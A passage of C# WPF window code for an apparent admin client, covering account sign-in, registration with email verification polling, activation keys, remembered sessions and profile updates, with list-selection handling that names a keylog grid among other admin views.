                     UsersList, SelectedUserHostsList, GalleryItemsList, KeylogGrid,
                     AdminFundingAuditGrid, EmailDeliveriesList
                 })
        {
            if (grid is null || ReferenceEquals(grid, keepGrid))
                continue;
            if (grid is CenteredDataGrid centeredGrid)
                centeredGrid.ClearSelectionAndMemory();
            else
                grid.UnselectAll();
        }

        foreach (var list in new[] { NotificationsList, EmailTemplatesList, EmailTemplateVariablesList })
        {
            if (list is not null
                && !ReferenceEquals(list, keepList)
                && !ReferenceEquals(list, keepList2))
            {
                list.UnselectAll();
            }
        }

        if (hadInvitationSelection && !keepInvitationSelection)
        {
            _invitationEditorLoadVersion++;
            ClearInvitationComposerFields();
            ClearInvitationPreview();
            UpdateAllInvitationSelectionIndicators();
        }
    }

    private void RestoreSelections()
    {
        if (_selectedUserId is Guid userId)
        {
            var selectedUser = UsersList.SelectedItem as UserDto;
            if (selectedUser?.Id != userId)
            {
                var user = _adminVm.FilteredUsers.FirstOrDefault(u => u.Id == userId);
                if (user is not null)
                {
                    UsersList.SelectedItem = user;
                    _selectedUserIndex = UsersList.SelectedIndex;
                }
            }
        }

        // InvitationLinksGrid and OverviewInvitationsList are CenteredDataGrids with
        // SelectionKeyPath="Id"; they restore their own multi-selection across
        // collection refreshes. Calling SelectedItem here would collapse a 3-row
        // selection back to one row and resurrect explicit deselections.
        if (!RestoreSelectorSelection(NotificationsList, _adminVm.NotificationsView.Cast<UserNotificationDto>().ToList(),
                item => item.Id.ToString("N"), _selectedNotificationKey, _selectedNotificationIndex))
        {
            _selectedNotificationKey = null;
            _selectedNotificationIndex = -1;
        }
        if (!RestoreSelectorSelection(EmailTemplatesList, _adminVm.EmailTemplates,
                item => item.Key,
                string.IsNullOrEmpty(_selectedEmailTemplateKey) ? null : _selectedEmailTemplateKey))
        {
            _selectedEmailTemplateKey = string.Empty;
        }

        if (_selectedDeviceId is Guid deviceId)
        {
            var selectedDevice = DevicesList.SelectedItem as DeviceDto;
            if (selectedDevice?.Id != deviceId)
            {
                var device = _adminVm.FilteredDevices.FirstOrDefault(d => d.Id == deviceId);
                if (device is not null)
                    DevicesList.SelectedItem = device;
            }
        }
    }

    private string? _pendingVerificationEmail;
    private EmailTemplateDto? _selectedEmailTemplate;
    private int _emailTemplateSelectionVersion;
    private string _selectedEmailTemplateKey = string.Empty;

    private void BeginUi(Action action)
    {
        if (_isClosing || Dispatcher.HasShutdownStarted || Dispatcher.HasShutdownFinished)
            return;

        if (Dispatcher.CheckAccess())
        {
            action();
            return;
        }

        try
        {
            Dispatcher.BeginInvoke(DispatcherPriority.Normal, action);
        }
        catch
        {
            // Ignore shutdown dispatch races.
        }
    }

    /// <summary>
    /// Central safe entry point for UI event handlers. Any exception is logged and
    /// surfaced as a non-fatal notification instead of escaping an async void handler.
    /// </summary>
    private async Task RunUiActionAsync(Func<Task> action, string context)
    {
        try
        {
            await action();
        }
        catch (OperationCanceledException)
        {
        }
        catch (Exception ex)
        {
            ReportUiException(ex, context);
        }
    }

    internal void ReportUiException(Exception ex, string? context = null)
    {
        DiagnosticLogBuffer.RecordError("UI." + (context ?? "Action"), ex.Message, ex);
        try
        {
            ShowTopNotification(
                $"An unexpected UI error occurred{(string.IsNullOrWhiteSpace(context) ? string.Empty : $" ({context})")}. The action was stopped safely.",
                TopNotificationKind.Error);
        }
        catch
        {
            // Never let the fallback handler throw.
        }
    }

    private void NavButton_Click(object sender, RoutedEventArgs e)
    {
        if (sender is FrameworkElement fe && fe.Tag is string tag && Enum.TryParse<AdminNavSection>(tag, out var section))
            NavigateToSection(section);
    }

    private void DismissErrorButton_Click(object sender, RoutedEventArgs e)
    {
        _pendingVerificationEmail = null;
        ResendVerificationBannerButton.Visibility = Visibility.Collapsed;
        GlobalErrorBanner.Visibility = Visibility.Collapsed;
        _adminVm.DismissError();
    }

    private void ForgotPasswordButton_Click(object sender, RoutedEventArgs e)
    {
        var serverUrl = BackendUrlBox.Text.Trim();
        var email = !string.IsNullOrWhiteSpace(EmailBox.Text) ? EmailBox.Text.Trim() : _sessionClient.SignedInEmail;
        var dlg = new ForgotPasswordDialog(_sessionClient, serverUrl, email)
        {
            Owner = IsLoaded ? this : null
        };
        ThemeManager.ApplyTheme(_currentTheme, dlg.Resources);
        dlg.ShowDialog();
        if (dlg.PasswordWasReset)
        {
            SetActivityStatus("Your password has been updated. Sign in with your new password.");
        }
    }

    private void ResendVerificationBannerButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => ResendVerificationBannerButton_ClickCoreAsync(sender, e), "ResendVerificationBannerButton_Click");

    private async Task ResendVerificationBannerButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var email = _pendingVerificationEmail ?? EmailBox.Text.Trim();
        var serverUrl = BackendUrlBox.Text.Trim();
        if (string.IsNullOrWhiteSpace(email) || string.IsNullOrWhiteSpace(serverUrl))
            return;

        ResendVerificationBannerButton.IsEnabled = false;
        try
        {
            var res = await _sessionClient.ResendVerificationEmailAsync(serverUrl, email);
            SetActivityStatus(res.Message);
            GlobalErrorText.Text = res.Message;
        }
        catch (Exception ex)
        {
            SetActivityStatus(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
        finally
        {
            ResendVerificationBannerButton.IsEnabled = true;
        }
    }
    private void PortalControllerButton_Click(object sender, RoutedEventArgs e) => ShowSignInMode();

    private void PortalAdminButton_Click(object sender, RoutedEventArgs e) => ShowCreateAccountMode();

    private void ShowSignInMode()
    {
        StopRegistrationPolling();
        StopResendCountdown();
        AuthPortalTabsGrid.Visibility = Visibility.Visible;
        AuthActivationHeadingText.Visibility = Visibility.Visible;
        AuthActivationSubtitleText.Visibility = Visibility.Visible;
        AuthAlreadyHaveAccountButton.Visibility = Visibility.Visible;
        PortalControllerButton.Style = (Style)FindResource("PrimaryButtonStyle");
        PortalAdminButton.Style = (Style)FindResource("SecondaryButtonStyle");
        AuthPortalHeadingText.Text = "User Sign-In";
        AuthPortalSubtitleText.Text = "Sign in with your email address and password.";
        SignInButton.Content = "Sign In";
        SignInFormPanel.Visibility = Visibility.Visible;
        AuthActivationPanel.Visibility = Visibility.Collapsed;
        ShowTemporaryGlobalError(null);
    }

    private void ShowCreateAccountMode()
    {
        StopRegistrationPolling();
        StopResendCountdown();
        AuthPortalTabsGrid.Visibility = Visibility.Visible;
        AuthActivationHeadingText.Visibility = Visibility.Visible;
        AuthActivationSubtitleText.Visibility = Visibility.Visible;
        AuthAlreadyHaveAccountButton.Visibility = Visibility.Visible;
        PortalControllerButton.Style = (Style)FindResource("SecondaryButtonStyle");
        PortalAdminButton.Style = (Style)FindResource("PrimaryButtonStyle");
        AuthPortalHeadingText.Text = "Create Account";
        AuthPortalSubtitleText.Text = "Register with a unique username, email address and password, then verify your email.";
        SignInButton.Content = "Sign In";
        SignInFormPanel.Visibility = Visibility.Collapsed;
        AuthActivationPanel.Visibility = Visibility.Visible;
        AuthRegFormPanel.Visibility = Visibility.Visible;
        AuthVerificationPanel.Visibility = Visibility.Collapsed;
        AuthActivationKeyPanel.Visibility = Visibility.Collapsed;
        AuthRegStatusText.Visibility = Visibility.Collapsed;
        AuthActivationStatusText.Visibility = Visibility.Collapsed;
        AuthVerificationStatusText.Text = string.Empty;
        _registrationTrackingToken = null;
        _registrationEmail = string.Empty;
        _registrationPollFailures = 0;
        AuthRegUsernameBox.Focus();
        ShowTemporaryGlobalError(null);
    }

    private void ShowVerifyEmailMode(DateTimeOffset? resendAvailableAtUtc = null)
    {
        AuthPortalTabsGrid.Visibility = Visibility.Collapsed;
        AuthActivationHeadingText.Visibility = Visibility.Collapsed;
        AuthActivationSubtitleText.Visibility = Visibility.Collapsed;
        AuthAlreadyHaveAccountButton.Visibility = Visibility.Collapsed;
        AuthPortalHeadingText.Text = "Verify your email address";
        AuthPortalSubtitleText.Text = "Check your inbox and open the verification link.";
        SignInFormPanel.Visibility = Visibility.Collapsed;
        AuthActivationPanel.Visibility = Visibility.Visible;
        AuthRegFormPanel.Visibility = Visibility.Collapsed;
        AuthVerificationPanel.Visibility = Visibility.Visible;
        AuthActivationKeyPanel.Visibility = Visibility.Collapsed;
        AuthVerificationEmailText.Text = $"An email has been sent to {_registrationEmail}.";
        AuthVerificationStatusText.Text = string.Empty;
        StartResendCountdown(resendAvailableAtUtc ?? DateTimeOffset.UtcNow.AddSeconds(60));
        AuthVerificationPanel.BringIntoView();
    }

    private void ShowActivationOnlyMode()
    {
        StopRegistrationPolling();
        StopResendCountdown();
        AuthPortalTabsGrid.Visibility = Visibility.Collapsed;
        AuthActivationHeadingText.Visibility = Visibility.Collapsed;
        AuthActivationSubtitleText.Visibility = Visibility.Collapsed;
        AuthAlreadyHaveAccountButton.Visibility = Visibility.Collapsed;
        AuthPortalHeadingText.Text = "Activate Account";
        AuthPortalSubtitleText.Text = "Your email is verified. Enter Administrator-issued activation key.";
        SignInFormPanel.Visibility = Visibility.Collapsed;
        AuthActivationPanel.Visibility = Visibility.Visible;
        AuthRegFormPanel.Visibility = Visibility.Collapsed;
        AuthVerificationPanel.Visibility = Visibility.Collapsed;
        AuthActivationKeyPanel.Visibility = Visibility.Visible;
        AuthActivationStatusText.Text = "Email verified. Enter Administrator-issued activation key.";
        AuthActivationStatusText.Visibility = Visibility.Visible;
        AuthRegKeyBox.Focus();
    }

    private void StartResendCountdown(DateTimeOffset availableAtUtc)
    {
        StopResendCountdown();
        _resendAvailableAtUtc = availableAtUtc;
        UpdateResendCountdown();
        _resendCountdownTimer = new DispatcherTimer(DispatcherPriority.Background, Dispatcher)
        {
            Interval = TimeSpan.FromSeconds(1)
        };
        _resendCountdownTimer.Tick += (_, _) => UpdateResendCountdown();
        _resendCountdownTimer.Start();
    }

    private void StopResendCountdown()
    {
        _resendCountdownTimer?.Stop();
        _resendCountdownTimer = null;
        _resendAvailableAtUtc = DateTimeOffset.MinValue;
    }

    private void UpdateResendCountdown()
    {
        var remaining = _resendAvailableAtUtc - DateTimeOffset.UtcNow;
        if (remaining <= TimeSpan.Zero)
        {
            StopResendCountdown();
            ResendVerificationButton.IsEnabled = true;
            ResendVerificationButton.Content = "Resend Verification Email";
            return;
        }

        ResendVerificationButton.IsEnabled = false;
        ResendVerificationButton.Content = $"Resend in {Math.Max(1, (int)Math.Ceiling(remaining.TotalSeconds))}s";
    }

    private void StopRegistrationPolling()
    {
        _registrationPollTimer?.Stop();
        _registrationPollTimer = null;
    }

    private void StartRegistrationPolling()
    {
        StopRegistrationPolling();
        _registrationPollTimer = new DispatcherTimer(DispatcherPriority.Background, Dispatcher)
        {
            Interval = TimeSpan.FromSeconds(3)
        };
        _registrationPollTimer.Tick += async (_, _) => await PollRegistrationStatusAsync();
        _registrationPollTimer.Start();
    }

    private async Task PollRegistrationStatusAsync()
    {
        if (string.IsNullOrWhiteSpace(_registrationTrackingToken))
        {
            StopRegistrationPolling();
            return;
        }

        try
        {
            var status = await _sessionClient.GetRegistrationStatusAsync(
                CurrentServerUrl(),
                _registrationTrackingToken,
                CancellationToken.None);
            _registrationPollFailures = 0;

            switch (status.Status)
            {
                case "verified_pending_activation":
                    ShowActivationOnlyMode();
                    break;
                case "activated":
                    StopRegistrationPolling();
                    _registrationTrackingToken = null;
                    ShowSignInMode();
                    EmailBox.Text = status.Email ?? _registrationEmail;
                    AuthPortalSubtitleText.Text = "Account activated successfully. Sign in with your email address and password.";
                    PasswordBox.Focus();
                    break;
                case "expired":
                case "unknown":
                case "unavailable":
                    StopRegistrationPolling();
                    AuthVerificationStatusText.Text = status.Message;
                    ResendVerificationButton.IsEnabled = true;
                    break;
                default:
                    AuthVerificationStatusText.Text = "Waiting for email verification...";
                    break;
            }
        }
        catch (Exception ex)
        {
            _registrationPollFailures++;
            if (_registrationPollFailures >= 5)
                AuthVerificationStatusText.Text = $"Verification service temporarily unavailable. Retrying... {UserFriendlyErrorMapper.ToFriendlyMessage(ex)}";
        }
    }

    private void ResendVerificationButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => ResendVerificationButton_ClickCoreAsync(sender, e), "ResendVerificationButton_Click");

    private async Task ResendVerificationButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (string.IsNullOrWhiteSpace(_registrationEmail))
            return;

        ResendVerificationButton.IsEnabled = false;
        ResendVerificationButton.Content = "Sending...";
        try
        {
            var result = await _sessionClient.ResendVerificationEmailAsync(CurrentServerUrl(), _registrationEmail);
            AuthVerificationStatusText.Text = result.Message;
            ShowInlineFeedback(AuthVerificationStatusText, result.Message, InlineFeedbackKind.Success);
            StartResendCountdown(DateTimeOffset.UtcNow.AddSeconds(
                Math.Max(1, result.RetryAfterSeconds ?? 60)));
        }
        catch (Exception ex)
        {
            AuthVerificationStatusText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
            ShowInlineFeedback(AuthVerificationStatusText, AuthVerificationStatusText.Text, InlineFeedbackKind.Error);
            StartResendCountdown(DateTimeOffset.UtcNow.AddSeconds(30));
        }
    }

    private void RestartRegistrationButton_Click(object sender, RoutedEventArgs e)
    {
        _registrationRequestId = Guid.NewGuid().ToString("N");
        StopResendCountdown();
        ShowCreateAccountMode();
    }

    private void AuthRegPasswordToggleButton_Click(object sender, RoutedEventArgs e)
    {
        _isAuthRegPasswordVisible = !_isAuthRegPasswordVisible;
        if (_isAuthRegPasswordVisible)
        {
            AuthRegVisiblePasswordBox.Text = AuthRegPasswordBox.Password;
            AuthRegPasswordBox.Visibility = Visibility.Collapsed;
            AuthRegVisiblePasswordBox.Visibility = Visibility.Visible;
            AuthRegPasswordEyeIcon.Data = Geometry.Parse("M2,12 C5,6 9,4 12,4 C15,4 19,6 22,12 C19,18 15,20 12,20 C9,20 5,18 2,12 Z");
            AuthRegVisiblePasswordBox.Focus();
            AuthRegVisiblePasswordBox.CaretIndex = AuthRegVisiblePasswordBox.Text.Length;
        }
        else
        {
            AuthRegPasswordBox.Password = AuthRegVisiblePasswordBox.Text;
            AuthRegVisiblePasswordBox.Visibility = Visibility.Collapsed;
            AuthRegPasswordBox.Visibility = Visibility.Visible;
            AuthRegPasswordEyeIcon.Data = Geometry.Parse("M2,12 C5,6 9,4 12,4 C15,4 19,6 22,12 C19,18 15,20 12,20 C9,20 5,18 2,12 Z M12,9 A3,3 0 1 0 12,15 A3,3 0 1 0 12,9 Z");
        }
    }

    private void AuthRegConfirmPasswordToggleButton_Click(object sender, RoutedEventArgs e)
    {
        _isAuthRegConfirmPasswordVisible = !_isAuthRegConfirmPasswordVisible;
        if (_isAuthRegConfirmPasswordVisible)
        {
            AuthRegVisibleConfirmPasswordBox.Text = AuthRegConfirmPasswordBox.Password;
            AuthRegConfirmPasswordBox.Visibility = Visibility.Collapsed;
            AuthRegVisibleConfirmPasswordBox.Visibility = Visibility.Visible;
            AuthRegConfirmPasswordEyeIcon.Data = Geometry.Parse("M2,12 C5,6 9,4 12,4 C15,4 19,6 22,12 C19,18 15,20 12,20 C9,20 5,18 2,12 Z");
            AuthRegVisibleConfirmPasswordBox.Focus();
            AuthRegVisibleConfirmPasswordBox.CaretIndex = AuthRegVisibleConfirmPasswordBox.Text.Length;
        }
        else
        {
            AuthRegConfirmPasswordBox.Password = AuthRegVisibleConfirmPasswordBox.Text;
            AuthRegVisibleConfirmPasswordBox.Visibility = Visibility.Collapsed;
            AuthRegConfirmPasswordBox.Visibility = Visibility.Visible;
            AuthRegConfirmPasswordEyeIcon.Data = Geometry.Parse("M2,12 C5,6 9,4 12,4 C15,4 19,6 22,12 C19,18 15,20 12,20 C9,20 5,18 2,12 Z M12,9 A3,3 0 1 0 12,15 A3,3 0 1 0 12,9 Z");
        }
    }

    private void TogglePasswordVisibilityButton_Click(object sender, RoutedEventArgs e)
    {
        _isPasswordVisible = !_isPasswordVisible;
        if (_isPasswordVisible)
        {
            VisiblePasswordBox.Text = PasswordBox.Password;
            PasswordBox.Visibility = Visibility.Collapsed;
            VisiblePasswordBox.Visibility = Visibility.Visible;
            TogglePasswordVisibilityButton.Content = "Hide";
        }
        else
        {
            PasswordBox.Password = VisiblePasswordBox.Text;
            VisiblePasswordBox.Visibility = Visibility.Collapsed;
            PasswordBox.Visibility = Visibility.Visible;
            TogglePasswordVisibilityButton.Content = "Show";
        }
    }

    private void ToggleRegisterPanelButton_Click(object sender, RoutedEventArgs e) => ShowCreateAccountMode();

    private void AuthRegUsernameBox_TextChanged(object sender, TextChangedEventArgs e)
    {
        if (_usernameCheckTimer is null)
        {
            _usernameCheckTimer = new DispatcherTimer { Interval = TimeSpan.FromMilliseconds(450) };
            _usernameCheckTimer.Tick += async (_, _) =>
            {
                _usernameCheckTimer!.Stop();
                await CheckUsernameAvailabilityAsync();
            };
        }
        _usernameCheckTimer.Stop();
        _usernameCheckTimer.Start();
    }

    private async Task CheckUsernameAvailabilityAsync()
    {
        var username = AuthRegUsernameBox.Text.Trim();
        if (string.IsNullOrWhiteSpace(username))
        {
            AuthRegUsernameStatusText.Text = string.Empty;
            AuthRegSubmitButton.IsEnabled = true;
            return;
        }

        try
        {
            var result = await _sessionClient.CheckUsernameAsync(CurrentServerUrl(), username);
            AuthRegUsernameStatusText.Text = result.Message;
            AuthRegUsernameStatusText.Foreground = result.Available
                ? (Brush)FindResource("SuccessBrush")
                : (Brush)FindResource("DangerBrush");
            AuthRegSubmitButton.IsEnabled = result.Available;
        }
        catch (Exception ex)
        {
            AuthRegUsernameStatusText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
            AuthRegUsernameStatusText.Foreground = (Brush)FindResource("MutedTextBrush");
        }
    }

    private void AuthRegSubmitButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => AuthRegSubmitButton_ClickCoreAsync(sender, e), "AuthRegSubmitButton_Click");

    private async Task AuthRegSubmitButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var username = AuthRegUsernameBox.Text.Trim();
        var email = AuthRegEmailBox.Text.Trim();
        var password = _isAuthRegPasswordVisible ? AuthRegVisiblePasswordBox.Text : AuthRegPasswordBox.Password;
        var confirm = _isAuthRegConfirmPasswordVisible ? AuthRegVisibleConfirmPasswordBox.Text : AuthRegConfirmPasswordBox.Password;

        if (string.IsNullOrWhiteSpace(username) || string.IsNullOrWhiteSpace(email)
            || string.IsNullOrWhiteSpace(password) || string.IsNullOrWhiteSpace(confirm))
        {
            ShowTemporaryGlobalError("Enter username, email address, password, and confirm password.");
            return;
        }
        if (!PasswordPolicyValidator.IsValidEmailFormat(email))
        {
            ShowTemporaryGlobalError("Enter a valid email address with a domain, for example name@example.com.");
            return;
        }
        if (!UsernamePolicy.TryValidate(username, out var normalizedUsername, out var usernameError))
        {
            AuthRegUsernameStatusText.Text = usernameError;
            AuthRegUsernameStatusText.Foreground = (Brush)FindResource("DangerBrush");
            ShowTemporaryGlobalError(usernameError);
            return;
        }
        username = normalizedUsername;
        if (!string.Equals(password, confirm, StringComparison.Ordinal))
        {
            ShowTemporaryGlobalError("Passwords do not match.");
            return;
        }
        if (!PasswordPolicyValidator.TryValidate(password, out var policyError))
        {
            ShowTemporaryGlobalError(policyError);
            return;
        }

        AuthRegSubmitButton.IsEnabled = false;
        ShowTemporaryGlobalError(null);
        AuthRegStatusText.Visibility = Visibility.Collapsed;
        try
        {
            var result = await _sessionClient.RegisterUserAccountAsync(
                CurrentServerUrl(),
                new RegisterAccountRequestDto(username, email, password, confirm, _registrationRequestId));
            if (!result.Accepted || string.IsNullOrWhiteSpace(result.TrackingToken))
                throw new InvalidOperationException(result.Message);

            _registrationTrackingToken = result.TrackingToken;
            _registrationEmail = result.Email ?? email;
            AuthRegPasswordBox.Clear();
            AuthRegVisiblePasswordBox.Clear();
            AuthRegConfirmPasswordBox.Clear();
            AuthRegVisibleConfirmPasswordBox.Clear();
            EmailBox.Text = _registrationEmail;
            ShowVerifyEmailMode(result.ResendAvailableAtUtc);
            StartRegistrationPolling();
        }
        catch (Exception ex)
        {
            ShowTemporaryGlobalError(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
        finally
        {
            AuthRegSubmitButton.IsEnabled = true;
        }
    }

    private void AuthActivateButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => AuthActivateButton_ClickCoreAsync(sender, e), "AuthActivateButton_Click");

    private async Task AuthActivateButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var email = !string.IsNullOrWhiteSpace(_registrationEmail) ? _registrationEmail : AuthRegEmailBox.Text.Trim();
        var key = AuthRegKeyBox.Text.Trim();
        if (string.IsNullOrWhiteSpace(email) || string.IsNullOrWhiteSpace(key))
        {
            ShowTemporaryGlobalError("Enter your verified email address and activation key.");
            return;
        }

        AuthActivateButton.IsEnabled = false;
        AuthActivationStatusText.Visibility = Visibility.Collapsed;
        try
        {
            var result = await _sessionClient.ActivateUserAccountAsync(
                CurrentServerUrl(),
                new ActivateUserAccountRequestDto(email, key));
            AuthRegKeyBox.Clear();
            _registrationTrackingToken = null;
            _registrationRequestId = Guid.NewGuid().ToString("N");
            AuthActivationPanel.Visibility = Visibility.Collapsed;
            ShowSignInMode();
            EmailBox.Text = result.Email;
            PasswordBox.Focus();
            AuthPortalSubtitleText.Text = "Account activated successfully. Sign in with your email address and password.";
        }
        catch (Exception ex)
        {
            ShowTemporaryGlobalError(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
        finally
        {
            AuthActivateButton.IsEnabled = true;
        }
    }

    private string CurrentServerUrl() =>
        !string.IsNullOrWhiteSpace(_sessionClient.BackendBaseUrl)
            ? _sessionClient.BackendBaseUrl
            : (!string.IsNullOrWhiteSpace(BackendUrlBox.Text) ? BackendUrlBox.Text.Trim() : ControllerConfiguration.DefaultBackendBaseUrl);

    private async Task ApplySignedInUiAsync()
    {
        NavSignOutButton.IsEnabled = true;
        RefreshAllButton.IsEnabled = true;
                ConfigStatusText.Text = $"Signed in as {AccountIdentity.DisplayEmail(_sessionClient.SignedInEmail)}";
        AuthActivationPanel.Visibility = Visibility.Collapsed;
        _adminVm.NotifyAuthChanged();
        await _adminVm.RefreshAllAsync();
        SyncProfileFields();
        SyncChromeFromViewModel();
    }

    private void PopulateRememberedCredentials()
    {
        var remembered = _configStore.LoadRememberedCredentials();
        if (remembered is null)
            return;

        RememberMeCheckBox.IsChecked = true;
        if (string.IsNullOrWhiteSpace(EmailBox.Text))
            EmailBox.Text = remembered.Identifier;
        PasswordBox.Password = remembered.Password;
        VisiblePasswordBox.Text = remembered.Password;
        _isPasswordVisible = false;
        VisiblePasswordBox.Visibility = Visibility.Collapsed;
        PasswordBox.Visibility = Visibility.Visible;
    }

    private void RememberMeCheckBox_Changed(object sender, RoutedEventArgs e)
    {
        if (RememberMeCheckBox.IsChecked != true)
            _configStore.ClearRememberedSession();
    }

    private void AuthShellGrid_PreviewKeyDown(object sender, KeyEventArgs e)
    {
        if (e.Key != Key.Enter || SignInFormPanel.Visibility != Visibility.Visible || _signInInProgress)
            return;
        e.Handled = true;
        SignInButton.RaiseEvent(new RoutedEventArgs(System.Windows.Controls.Button.ClickEvent));
    }

    private void SignInButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => SignInButton_ClickCoreAsync(sender, e), "SignInButton_Click");

    private async Task SignInButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var email = EmailBox.Text.Trim();
        var password = _isPasswordVisible ? VisiblePasswordBox.Text : PasswordBox.Password;
        if (string.IsNullOrWhiteSpace(email) || string.IsNullOrWhiteSpace(password))
        {
            ShowInlineFeedback(AuthSignInStatusText, "Enter your email address and password.", InlineFeedbackKind.Error);
            return;
        }
        ClearInlineFeedback(AuthSignInStatusText);
        var rememberMe = RememberMeCheckBox?.IsChecked == true;
        await SignInProgrammaticallyAsync(
            CurrentServerUrl(),
            email,
            password,
            expectedRole: null,
            rememberMe: rememberMe);
    }

    private async Task TryRestoreRememberedSessionAsync()
    {
        if (_signInInProgress || _sessionClient.IsSignedIn)
            return;

        try
        {
            var auth = await _sessionClient.TryRestoreRememberedSessionAsync();
            if (auth is null)
                return;

            _signInInProgress = true;
            PasswordBox.Clear();
            VisiblePasswordBox.Clear();
            NavSignOutButton.IsEnabled = true;
            RefreshAllButton.IsEnabled = true;
            ConfigStatusText.Text = $"Signed in as {AccountIdentity.DisplayEmail(_sessionClient.SignedInEmail)}";
            _adminVm.NotifyAuthChanged();
            await _adminVm.RefreshAllAsync();
            SyncProfileFields();
            SyncChromeFromViewModel();
            SetActivityStatus($"Welcome back, {AccountIdentity.DisplayEmail(_sessionClient.SignedInEmail)}.");
        }
        catch
        {
            // Remember Me is best-effort; the normal sign-in form stays usable.
        }
        finally
        {
            _signInInProgress = false;
        }
    }

    internal async Task SignInProgrammaticallyAsync(
        string backendUrl,
        string email,
        string password,
        string? mfaCode = null,
        string? expectedRole = null,
        string? emailTwoFactorCode = null,
        Guid? emailTwoFactorChallengeId = null,
        bool rememberMe = false)
    {
        if (_signInInProgress)
            return;
        _signInInProgress = true;
        try
        {
            SignInButton.IsEnabled = false;
            _pendingVerificationEmail = null;
            ResendVerificationBannerButton.Visibility = Visibility.Collapsed;
            ShowTemporaryGlobalError(null);
            BackendUrlBox.Text = backendUrl;
            await _sessionClient.SignInAsync(
                backendUrl,
                email,
                password,
                mfaCode,
                expectedRole: expectedRole,
                emailTwoFactorCode: emailTwoFactorCode,
                emailTwoFactorChallengeId: emailTwoFactorChallengeId,
                rememberMe: rememberMe);
            PasswordBox.Clear();
            VisiblePasswordBox.Clear();
            NavSignOutButton.IsEnabled = true;
            RefreshAllButton.IsEnabled = true;
                        ConfigStatusText.Text = $"Signed in as {AccountIdentity.DisplayEmail(_sessionClient.SignedInEmail)}";
            _adminVm.NotifyAuthChanged();
            await _adminVm.RefreshAllAsync();
            SyncProfileFields();
            SyncChromeFromViewModel();
        }
        catch (AuthApiException authEx)
        {
            var friendly = UserFriendlyErrorMapper.ToFriendlyMessage(authEx);
            SetActivityStatus(friendly);
            ShowTemporaryGlobalError(friendly);
            if (authEx.CanResendVerification)
            {
                _pendingVerificationEmail = authEx.Email ?? email;
                _registrationEmail = _pendingVerificationEmail;
                ResendVerificationBannerButton.Visibility = Visibility.Visible;
                ShowVerifyEmailMode(DateTimeOffset.UtcNow.AddSeconds(60));
            }
            if (string.Equals(authEx.ErrorCode, "activation_required", StringComparison.OrdinalIgnoreCase))
            {
                _registrationEmail = authEx.Email ?? email;
                AuthRegEmailBox.Text = _registrationEmail;
                ShowActivationOnlyMode();
            }
            SignInButton.IsEnabled = true;
        }
        catch (Exception ex)
        {
            var friendly = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
            SetActivityStatus(friendly);
            ShowTemporaryGlobalError(friendly);
            SignInButton.IsEnabled = true;
        }
        finally
        {
            _signInInProgress = false;
        }
    }

    private void AuthInput_KeyDown(object sender, KeyEventArgs e)
    {
        if (e.Key != Key.Enter)
            return;
        e.Handled = true;
        if (SignInButton.IsEnabled && !_signInInProgress)
            SignInButton.RaiseEvent(new RoutedEventArgs(System.Windows.Controls.Button.ClickEvent));
    }

    private void ProfileSaveNameButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => ProfileSaveNameButton_ClickCoreAsync(sender, e), "ProfileSaveNameButton_Click");

    private async Task ProfileSaveNameButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var currentUsername = _sessionClient.SignedInUsername ?? string.Empty;
        var nextUsername = ProfileUsernameBox.Text.Trim();
        if (!UsernamePolicy.TryValidate(nextUsername, out var normalizedUsername, out var usernameError))
        {
            ShowInlineFeedback(ProfileNameStatusText, usernameError, InlineFeedbackKind.Error);
            return;
        }
        if (string.Equals(normalizedUsername, currentUsername, StringComparison.OrdinalIgnoreCase))
        {
            ShowInlineFeedback(ProfileNameStatusText, "No changes were made.", InlineFeedbackKind.NoChange);
            return;
        }

        ProfileSaveNameButton.IsEnabled = false;
        ClearInlineFeedback(ProfileNameStatusText);
        try
        {
            await _sessionClient.UpdateProfileAsync(normalizedUsername, normalizedUsername);
            SyncProfileFields();
            SyncChromeFromViewModel();
            ShowInlineFeedback(ProfileNameStatusText, "Profile saved.", InlineFeedbackKind.Success);
        }
        catch (Exception ex)
        {
            ShowInlineFeedback(ProfileNameStatusText, UserFriendlyErrorMapper.ToFriendlyMessage(ex), InlineFeedbackKind.Error);
        }
        finally
        {
            ProfileSaveNameButton.IsEnabled = true;
        }
    }

    private void ProfileForgotPasswordButton_Click(object sender, RoutedEventArgs e)
    {
        var dialog = new ForgotPasswordDialog(
            _sessionClient,
            CurrentServerUrl(),
            _sessionClient.SignedInEmail)
        {
            Owner = this
        };
        dialog.ShowDialog();
    }

    private void ProfileRequestEmailChangeButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => ProfileRequestEmailChangeButton_ClickCoreAsync(sender, e), "ProfileRequestEmailChangeButton_Click");

    private async Task ProfileRequestEmailChangeButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var newEmail = ProfileNewEmailBox.Text.Trim();
        var currentPassword = ProfileEmailPasswordBox.Password;
        if (string.IsNullOrWhiteSpace(newEmail))
        {
            ShowInlineFeedback(ProfileEmailStatusText, "Enter the new email address.", InlineFeedbackKind.Error);
            return;
        }
        if (string.Equals(newEmail, _sessionClient.SignedInEmail, StringComparison.OrdinalIgnoreCase))
        {
            ShowInlineFeedback(ProfileEmailStatusText, "No changes were made.", InlineFeedbackKind.NoChange);
            return;
        }
        if (string.IsNullOrWhiteSpace(currentPassword))
        {
            ShowInlineFeedback(ProfileEmailStatusText, "Enter your current password.", InlineFeedbackKind.Error);
            return;
        }

        ProfileRequestEmailChangeButton.IsEnabled = false;
        ClearInlineFeedback(ProfileEmailStatusText);
        try
        {
